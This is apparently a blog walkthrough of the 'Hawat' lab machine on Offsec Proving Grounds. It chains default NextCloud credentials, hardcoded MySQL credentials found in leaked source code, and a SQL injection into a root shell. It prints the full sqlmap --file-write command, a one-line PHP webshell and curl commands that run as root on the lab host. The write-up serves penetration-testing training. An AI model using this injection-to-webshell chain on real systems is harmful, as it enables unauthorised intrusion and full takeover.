---
layout: post
title: "Offsec Proving Grounds - Hawat Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-04-19
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, rce, sqli, mysql, webshell]
img: ":2026-04-19-hawat/Pasted-image-20260419104541.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Hawat — Proving Grounds

**IP:** 192.168.241.147
**OS:** Linux (Arch)
**Stack:** NextCloud (Apache 2.4.46 / PHP 7.4.15) / Java Spring Issue Tracker (Tomcat) / nginx 1.18.0 (PHP)
**Vulnerability chain:** NextCloud default creds (`admin:admin`) → download IssueTracker source code → hardcoded MySQL credentials + raw string concatenation SQLi → `phpinfo.php` leaks web root `/srv/http` → MySQL `INTO OUTFILE` writes PHP webshell → triggered via port 30455 PHP server → root shell (no privilege escalation required)

---

## 1. Overview

Hawat is a three-port box where the attack path requires reading between services rather than hammering a single endpoint. Port 50080 hosts NextCloud with default credentials — inside is the source code for the Java Issue Tracker on port 17445. That source code reveals both the MySQL credentials and an obvious SQL injection. A `phpinfo.php` page on port 30455 leaks the web root. The SQLi writes a PHP webshell there, and because the PHP server runs as root, the shell lands as root without any escalation step.

The key insight is the port split: injection happens on port 17445 (Java), but the shell is served and triggered from port 30455 (PHP). Missing that distinction is the most common reason this chain fails.

---

## 2. Reconnaissance

### 2.1 Port Scan

```bash
nmap -Pn -p- -sV -sC -A 192.168.241.147
```

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 8.4 |
| 17445 | HTTP | Apache Tomcat — Issue Tracker |
| 30455 | HTTP | nginx 1.18.0 (PHP) |
| 50080 | HTTP | Apache 2.4.46 / PHP 7.4.15 — NextCloud |

Three HTTP services on non-standard ports. Each one feeds the next.

### 2.2 Port 50080 — NextCloud

Browsing to port 50080 shows a NextCloud login page. Default credentials worked:

```
admin:admin
```

Inside NextCloud, I downloaded **IssueTracker.zip** — the full source code for the Java application running on port 17445.

### 2.3 Port 30455 — phpinfo leak

Directory enumeration on port 30455 found `/phpinfo.php`. The output confirmed the PHP web root:

```
$_SERVER['DOCUMENT_ROOT'] = /srv/http
```

Any file written to `/srv/http/` is accessible via port 30455.

### 2.4 Port 17445 — Issue Tracker source code review

Inside the downloaded source, `IssueController.java` contained hardcoded database credentials and a raw string concatenation query:

```java
connectionProps.put("user", "issue_user");
connectionProps.put("password", "ManagementInsideOld797");
conn = DriverManager.getConnection("jdbc:mysql://localhost:3306/issue_tracker", connectionProps);

String query = "SELECT message FROM issue WHERE priority='" + priority + "'";
```

The `priority` parameter is injected directly into the SQL query with no parameterization — a textbook SQLi. The endpoint is `POST /issue/checkByPriority`.

---

## 3. Vulnerability Identification

### Hardcoded credentials + SQLi in IssueController.java

The source code exposed both the MySQL account (`issue_user:ManagementInsideOld797`) and the injection point in one read. The query builds a `SELECT` with user input inserted as a string literal, making UNION-based and time-based injection straightforward.

### MySQL INTO OUTFILE → webshell

With the MySQL `FILE` privilege and a known writable web root (`/srv/http`), `INTO OUTFILE` can write arbitrary content to the filesystem — including a PHP webshell. The file lands in `/srv/http/` and is immediately served by the port 30455 PHP server.

---

## 4. Exploitation

### Step 1 — Register an account and obtain a session cookie

The Issue Tracker on port 17445 requires authentication. I registered a test account via the Register page, then captured the `JSESSIONID` cookie from the authenticated session.

### Step 2 — Write a PHP webshell via sqlmap --file-write

I created a minimal PHP webshell locally:

```bash
echo '<?php system($_GET["c"]); ?>' > shell.php
```

Then used sqlmap's `--file-write` to deliver it via the SQLi to the PHP web root:

```bash
sqlmap -u "http://192.168.241.147:17445/issue/checkByPriority" \
  --data "priority=Normal" \
  -p priority \
  --cookie "JSESSIONID=<session>" \
  --dbms mysql \
  --file-write shell.php \
  --file-dest /srv/http/shell.php \
  --batch
```

sqlmap confirmed the file was written (the remote file is slightly larger than local — MySQL adds separators, but the PHP still executes correctly):

```
[INFO] the remote file '/srv/http/shell.php' is larger (72 B) than the local file 'shell.php' (29B)
```

**Why it works:** The `priority` parameter is inserted unsanitised into a `SELECT` query. A `UNION SELECT ... INTO OUTFILE` extension appends a second result set and redirects it to a file path. The `issue_user` MySQL account has the `FILE` privilege, and `/srv/http` is writable by the MySQL process. The resulting file is a valid PHP script the moment the port 30455 PHP interpreter processes it.

### Step 3 — Trigger the webshell from port 30455

```bash
curl "http://192.168.241.147:30455/shell.php?c=id"
# uid=0(root) gid=0(root) groups=0(root)
```

The PHP server runs as root — command execution is immediate with full privileges.

**Why it works — the port split:** The injection endpoint (port 17445) is a Java/Tomcat application that does not serve PHP files. Writing a `.php` file there does nothing. The file must land in the web root of the port 30455 PHP server (`/srv/http`). This is the critical detail: inject on 17445, trigger on 30455.

### Step 4 — Read flags

```bash
curl "http://192.168.241.147:30455/shell.php?c=cat+/root/proof.txt"
# 87425d6eaebb79e8de4a02b53587828a
```

---

## 5. Proof

```bash
# Via webshell:
curl "http://192.168.241.147:30455/shell.php?c=hostname+%26%26+whoami+%26%26+cat+/root/proof.txt"
```

```
hawat
root
87425d6eaebb79e8de4a02b53587828a
```

**local.txt:** not captured

---

## 6. What I Learned

**What worked:**
- Reading the source code before touching the Issue Tracker. The SQLi and MySQL credentials were both in `IssueController.java` — no fuzzing or guessing needed
- Checking `phpinfo.php` early on the PHP server. The `DOCUMENT_ROOT` value was the missing piece that made `INTO OUTFILE` viable

**What I got stuck on:**
- The port split. Triggering the webshell on port 17445 returns nothing — that server is Java, not PHP. The shell only executes when requested from port 30455. I revisited this box specifically to nail that step.

**Key takeaway:**
Multi-service boxes often have cross-service dependencies. Here: source code on service A reveals credentials for service B, phpinfo on service C gives the write target, and the shell is triggered from service C after injection through service B. Map the relationships between ports before starting exploitation. `INTO OUTFILE` webshells are a reliable technique when you have MySQL superuser or FILE privilege access — always check phpinfo for `DOCUMENT_ROOT` when PHP is in the stack.

---

## 7. References

- MySQL `INTO OUTFILE` webshell via SQLi (`UNION SELECT ... INTO OUTFILE '/srv/http/shell.php'`)
- sqlmap `--file-write` / `--file-dest` — reliable file write via time-based blind SQLi
- NextCloud default credentials (`admin:admin`) — source code leak vector
- phpinfo `$_SERVER['DOCUMENT_ROOT']` — web root discovery
